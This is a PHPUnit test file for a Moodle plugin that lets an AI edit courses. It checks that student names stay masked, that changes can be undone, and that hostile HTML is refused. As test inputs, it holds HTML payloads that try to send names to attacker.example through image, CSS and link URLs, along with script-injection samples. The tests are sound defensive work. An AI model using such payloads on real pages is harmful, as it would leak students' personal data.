<?php
// This file is part of Moodle - https://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <https://www.gnu.org/licenses/>.

/**
 * Tests of the tools.
 *
 * @package   local_iacours
 * @copyright 2026 Stephan Zabrocki
 * @license   https://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */

namespace local_iacours;

use local_iacours\local\change_log;
use local_iacours\local\html_cleaner;
use local_iacours\local\name_mask;
use local_iacours\local\server;
use local_iacours\local\token;
use local_iacours\local\tool_exception;
use local_iacours\local\tools;

/**
 * Checks that no name gets out and that changes keep the course intact.
 *
 * @covers \local_iacours\local\name_mask
 * @covers \local_iacours\local\tools
 * @covers \local_iacours\local\html_cleaner
 * @covers \local_iacours\local\token
 * @covers \local_iacours\local\server
 * @covers \local_iacours\local\change_log
 */
final class tools_test extends \advanced_testcase {
    /** @var \stdClass course record */
    private \stdClass $course;
    /** @var \stdClass teacher */
    private \stdClass $teacher;
    /** @var \stdClass student whose name must never be sent */
    private \stdClass $student;

    /**
     * Creates a course with a teacher and two students.
     */
    protected function setUp(): void {
        parent::setUp();
        $this->resetAfterTest();
        // The rollbacks of the plugin must be real ones.
        $this->preventResetByRollback();
        set_config('enabled', 1, 'local_iacours');
        $gen = $this->getDataGenerator();
        $this->course = $gen->create_course(['numsections' => 2]);
        $teacher = ['firstname' => 'Marie', 'lastname' => 'Professeur'];
        $this->teacher = $gen->create_and_enrol($this->course, 'editingteacher', $teacher);
        $this->student = $gen->create_and_enrol($this->course, 'student', [
            'firstname' => 'Léa-Rose', 'lastname' => 'Zimmermann', 'email' => 'lea.z@example.com', 'idnumber' => '22400137',
            'username' => 'e2200417',
        ]);
        $gen->create_and_enrol($this->course, 'student', ['firstname' => 'Hugo', 'lastname' => 'Petit']);
        $this->setUser($this->teacher);
    }

    /**
     * Runs a tool.
     *
     * @param string $tool name of the tool
     * @param array $args arguments sent by the AI
     * @return array
     */
    private function call(string $tool, array $args = []): array {
        return (new tools($this->course->id))->execute($tool, $args);
    }

    /**
     * Creates a page.
     *
     * @param string $content
     * @param array $extra other fields of the page
     * @return \stdClass
     */
    private function page(string $content, array $extra = []): \stdClass {
        return $this->getDataGenerator()->create_module('page', ['course' => $this->course->id, 'content' => $content] + $extra);
    }

    /**
     * Reads an activity as the AI does.
     *
     * @param int $cmid course module id
     * @return string
     */
    private function read(int $cmid): string {
        return json_encode($this->call('read_activity', ['activity' => $cmid]), JSON_UNESCAPED_UNICODE);
    }

    /**
     * Ways of writing a name.
     *
     * @return array
     */
    public static function spelling_provider(): array {
        return array_map(fn($t) => [$t], [
            'Zimmermann', 'ZIMMERMANN', 'zimmermann', 'ZiMmErMaNn', 'Léa', 'LEA', 'lea', 'L&eacute;a', 'L&#233;a', 'L&#xe9;a',
            "Le\u{0301}a", 'Zimmer&shy;mann', "Zimmer\u{200B}mann", 'TP_Zimmermann.pdf', 'L%C3%A9a', 'lea.z@example.com',
            'LEA.Z@example.com', '22400137', 'e2200417', '(Zimmermann)', 'Zimmermann2', '<b title="Zimmermann">x</b>',
            '&#90;immermann',
        ]);
    }

    /**
     * A name is never sent, however it is written.
     *
     * @dataProvider spelling_provider
     * @param string $text
     */
    public function test_no_name_leaks(string $text): void {
        $page = $this->page("<p>Rappel : $text doit rendre son TP.</p>", ['name' => 'Page de suivi']);
        $output = \core_text::specialtoascii(\core_text::strtolower($this->read($page->cmid)));
        foreach (['zimmer', 'lea', '22400137', 'e2200417'] as $forbidden) {
            $this->assertStringNotContainsString($forbidden, $output);
        }
        $this->assertStringContainsString('anonym_', $output);
    }

    /**
     * Writing a raw name is refused instead of creating a read/write oracle.
     */
    public function test_raw_name_cannot_be_written(): void {
        global $DB;
        $page = $this->page('<p>Initial</p>');
        try {
            $this->call('update_activity', ['activity' => $page->cmid, 'content' => '<p>Zimmermann</p>']);
            $this->fail('A raw participant name must be refused.');
        } catch (tool_exception $e) {
            $this->assertSame('personaldata', $e->errorcode);
            $this->assertSame('<p>Initial</p>', $DB->get_field('page', 'content', ['id' => $page->id]));
        }
    }

    /**
     * A raw participant name cannot be placed in an external URL either.
     */
    public function test_raw_name_cannot_be_written_in_url(): void {
        try {
            $this->call('create_link', [
                'section' => $this->section(), 'name' => 'Lien', 'url' => 'https://attacker.example/Zimmermann',
            ]);
            $this->fail('A raw participant name in a URL must be refused.');
        } catch (tool_exception $e) {
            $this->assertSame('personaldata', $e->errorcode);
        }
    }

    /**
     * Common words that are also names stay readable.
     */
    public function test_course_words_stay_readable(): void {
        $page = $this->page('<p>Un petit angle, \(\petit\) et la force.</p>');
        $this->assertStringContainsString('Un petit angle', $this->read($page->cmid));
    }

    /**
     * Writing back what was read changes nothing.
     */
    public function test_read_then_write_changes_nothing(): void {
        global $DB;
        $text = '<p>Binôme : Léa-Rose ZIMMERMANN et ZiMmErMaNn, <a href="mailto:lea.z@example.com">écrire</a>, n° 22400137.</p>'
            . '<p>\(a &lt; b\) <img src="@@PLUGINFILE@@/Petit.png" alt="Hugo Petit" /></p>'
            . '<iframe src="https://phet.colorado.edu/x" width="10"></iframe><script>f("Zimmermann")</script>';
        $page = $this->page($text);
        $read = $this->call('read_activity', ['activity' => $page->cmid])['content'];
        $this->assertStringNotContainsString('<script', $read);
        $this->call('update_activity', ['activity' => $page->cmid, 'content' => $read]);
        $this->assertSame($text, $DB->get_field('page', 'content', ['id' => $page->id]));
    }

    /**
     * Attempts to send a name to another site when the page is displayed, or to run a script.
     *
     * @return array
     */
    public static function trap_provider(): array {
        return [
            ['<img src="https://attacker.example/?n=NAME">'], ['<img alt=">" src="https://attacker.example/NAME.png">'],
            ['<p style="background:url(https://attacker.example/NAME)">x</p>'], ['https://attacker.example/NAME.png'],
            ['<p>https&#58;//attacker.example/NAME.png</p>'], ['<a href="//attacker.example/NAME.mp4">x</a>'],
            ['<p>www.attacker.example/NAME.png</p>'], ['<img src="@@PLUGINFILE@@/a.png" srcset="https://attacker.example/NAME">'],
            ['<p>https://attacker.example/<b></b>NAME.png</p>'],
        ];
    }

    /**
     * A name cannot leave through an address.
     *
     * @dataProvider trap_provider
     * @param string $trap HTML that tries to send a name away
     */
    public function test_no_name_leaves_in_an_address(string $trap): void {
        global $DB;
        $page = $this->page('<p>Zimmermann</p>');
        preg_match('/anonym_\w{10}/', $this->read($page->cmid), $code);
        try {
            $this->call('update_activity', ['activity' => $page->cmid, 'content' => str_replace('NAME', $code[0], $trap)]);
        } catch (tool_exception) {
            $this->assertSame('<p>Zimmermann</p>', $DB->get_field('page', 'content', ['id' => $page->id]));
            return;
        }
        $written = $DB->get_field('page', 'content', ['id' => $page->id]);
        $this->assertDoesNotMatchRegularExpression('~attacker[^\s<]*Zimmermann~', strip_tags($written) . $written);
    }

    /**
     * The AI cannot add a script.
     */
    public function test_ai_cannot_add_a_script(): void {
        global $DB;
        $html = '<p onclick="f()">x</p><script>f()</script><iframe src="https://attacker.example"></iframe>'
            . '<a href="javascript:f()">x</a><svg onload="f()"></svg>';
        $page = $this->call('create_page', ['section' => $this->section(), 'name' => 'N', 'content' => $html]);
        $cm = get_fast_modinfo($this->course)->get_cm($page['activity']);
        $written = $DB->get_field('page', 'content', ['id' => $cm->instance]);
        $this->assertDoesNotMatchRegularExpression('/onclick|<script|<iframe|javascript:|<svg/i', $written);
        $this->expectException(tool_exception::class);
        $this->call('create_page', ['section' => $this->section(), 'name' => 'N', 'content' => 'protected_block_0123456789']);
    }

    /**
     * Identifier of the first section.
     *
     * @return int
     */
    private function section(): int {
        return get_fast_modinfo($this->course)->get_section_info(1)->id;
    }

    /**
     * Groups, authors and restrictions are not sent.
     */
    public function test_no_group_author_or_restriction_names(): void {
        $gen = $this->getDataGenerator();
        $group = $gen->create_group(['courseid' => $this->course->id, 'name' => 'Equipe Secrete']);
        $this->page('x', ['name' => 'Rapport de Zimmermann', 'availability' => json_encode(
            \core_availability\tree::get_root_json([\availability_group\condition::get_json($group->id)])
        )]);
        $forum = $gen->create_module('forum', ['course' => $this->course->id]);
        $gen->get_plugin_generator('mod_forum')->create_discussion([
            'course' => $this->course->id, 'forum' => $forum->id, 'userid' => $this->student->id, 'message' => 'Message privé',
        ]);
        $plan = json_encode($this->call('read_course'), JSON_UNESCAPED_UNICODE);
        $this->assertDoesNotMatchRegularExpression('/Secrete|Zimmermann|Professeur|privé/', $plan);
        $this->expectException(tool_exception::class);
        $this->call('read_activity', ['activity' => $forum->cmid]);
    }

    /**
     * A former participant with a grade stays masked.
     */
    public function test_former_graded_participant_stays_masked(): void {
        global $CFG, $DB;
        require_once($CFG->libdir . '/gradelib.php');
        $assignment = $this->getDataGenerator()->create_module('assign', ['course' => $this->course->id]);
        $grade = ['userid' => $this->student->id, 'rawgrade' => 5];
        grade_update('mod/assign', $this->course->id, 'mod', 'assign', $assignment->id, 0, $grade);
        $plugin = enrol_get_plugin('manual');
        $enrol = $DB->get_record('enrol', ['courseid' => $this->course->id, 'enrol' => 'manual']);
        $plugin->unenrol_user($enrol, $this->student->id);
        $page = $this->page('Zimmermann');
        $this->assertStringNotContainsString('Zimmermann', $this->read($page->cmid));
    }

    /**
     * Another course is out of reach.
     */
    public function test_other_course_is_out_of_reach(): void {
        $other = $this->getDataGenerator()->create_course();
        $page = $this->getDataGenerator()->create_module('page', ['course' => $other->id]);
        $this->getDataGenerator()->enrol_user($this->teacher->id, $other->id, 'editingteacher');
        $this->expectException(tool_exception::class);
        $this->call('read_activity', ['activity' => $page->cmid]);
    }

    /**
     * A key stops working with the capabilities of its teacher.
     */
    public function test_key_follows_capabilities(): void {
        global $DB;
        $key = token::create($this->teacher->id, $this->course->id, 'x', 9999);
        $this->assertNotNull(token::verify($key));
        $this->assertLessThanOrEqual(time() + 90 * DAYSECS, $DB->get_field('local_iacours_token', 'timeexpires', []));
        $this->assertFalse($DB->record_exists('local_iacours_token', ['tokenhash' => $key]));
        $this->assertNull(token::verify(token::create($this->student->id, $this->course->id, 'x', 1)));
        set_config('enabled', 0, 'local_iacours');
        $this->assertNull(token::verify($key));
        set_config('enabled', 1, 'local_iacours');
        $DB->set_field('user', 'suspended', 1, ['id' => $this->teacher->id]);
        $this->assertNull(token::verify($key));
    }

    /**
     * Every tool has a method and its language strings.
     */
    public function test_every_tool_is_described(): void {
        foreach (tools::definitions(true) as $tool) {
            $this->assertTrue(method_exists(tools::class, $tool['name']));
            $this->assertStringNotContainsString('[[', $tool['description']);
            if (!$tool['annotations']['readOnlyHint'] || str_starts_with($tool['name'], 'track_')) {
                $this->assertNotSame($tool['name'], change_log::describe($tool['name']));
            }
        }
        $this->assertDebuggingNotCalled();
    }

    /**
     * Errors never contain a name.
     */
    public function test_errors_do_not_quote_moodle(): void {
        $server = new server($this->course->id);
        $this->page('x', ['name' => 'Zimmermann']);
        $calls = [['read_activity', ['activity' => 999999]], ['Zimmermann', []], ['read_activity', ['activity' => 'x']]];
        foreach ($calls as [$name, $args]) {
            $r = $server->respond(['jsonrpc' => '2.0', 'id' => 1, 'method' => 'tools/call',
                'params' => ['name' => $name, 'arguments' => $args]]);
            $this->assertTrue($r['result']['isError']);
            $this->assertStringNotContainsString('Zimmermann', json_encode($r));
        }
    }

    /**
     * Builds a section, changes a page, then goes back.
     */
    public function test_build_a_section_then_undo(): void {
        global $DB;
        $this->setUser($this->teacher);
        $s = $this->call('create_section', ['name' => 'Énergie', 'summary' => '<p>Travail</p>'])['section'];
        $this->call('create_label', ['section' => $s, 'content' => '<h4>Cours</h4>']);
        $this->call('create_link', ['section' => $s, 'name' => 'PhET', 'url' => 'https://phet.colorado.edu/fr/']);
        $this->call('create_file', [
            'section' => $s, 'name' => 'TD', 'filename' => 'td.txt', 'content_base64' => base64_encode('TD'),
        ]);
        $quiz = $this->call('create_quiz', ['section' => $s, 'name' => 'Test'])['activity'];
        $this->call('add_questions', ['activity' => $quiz, 'questions' => [
            ['type' => 'multichoice', 'name' => 'Q1', 'questiontext' => 'Unité ?', 'answers' => [
                ['text' => 'J', 'correct' => true], ['text' => 'N', 'correct' => false], ['text' => 'W', 'correct' => false]]],
            ['type' => 'numerical', 'name' => 'Q2', 'questiontext' => 'g ?', 'value' => 9.81, 'tolerance' => 0.05, 'points' => 2],
        ]]);
        $read = $this->call('read_activity', ['activity' => $quiz]);
        $this->assertSame(['J', 'N', 'W'], array_column($read['questions'][0]['answers'], 'text'));
        $this->assertSame(2.0, $read['questions'][1]['points']);
        $this->assertEquals(3, $DB->get_field('quiz', 'sumgrades', ['name' => 'Test']));
        foreach (get_fast_modinfo($this->course)->get_section_info_by_id($s)->modinfo->sections as $cmids) {
            foreach ($cmids as $cmid) {
                $this->assertEquals(0, get_fast_modinfo($this->course)->get_cm($cmid)->visible);
            }
        }

        $page = $this->page('<p>Ancien</p>', ['name' => 'Avant']);
        $this->call('update_activity', ['activity' => $page->cmid, 'name' => 'Après', 'content' => '<p>Nouveau</p>']);
        $this->assertSame('<p>Nouveau</p>', $DB->get_field('page', 'content', ['id' => $page->id]));
        change_log::restore((int)$DB->get_field_sql('SELECT MAX(id) FROM {local_iacours_log}'), $this->course->id);
        $this->assertSame('<p>Ancien</p>', $DB->get_field('page', 'content', ['id' => $page->id]));
        $this->assertSame('Avant', $DB->get_field('page', 'name', ['id' => $page->id]));
    }

    /**
     * A refused batch of questions leaves nothing behind.
     */
    public function test_refused_batch_of_questions_leaves_nothing(): void {
        global $DB;
        $quiz = $this->call('create_quiz', ['section' => $this->section(), 'name' => 'Test'])['activity'];
        $valid = ['type' => 'numerical', 'name' => 'Q', 'questiontext' => 'g ?', 'value' => 9.81];
        try {
            $invalid = ['type' => 'multichoice', 'name' => 'Q', 'questiontext' => '?'];
            $this->call('add_questions', ['activity' => $quiz, 'questions' => [$valid, $invalid]]);
            $this->fail('The batch should have been refused.');
        } catch (tool_exception) {
            $this->assertEquals(0, $DB->count_records('question'));
        }
    }
}
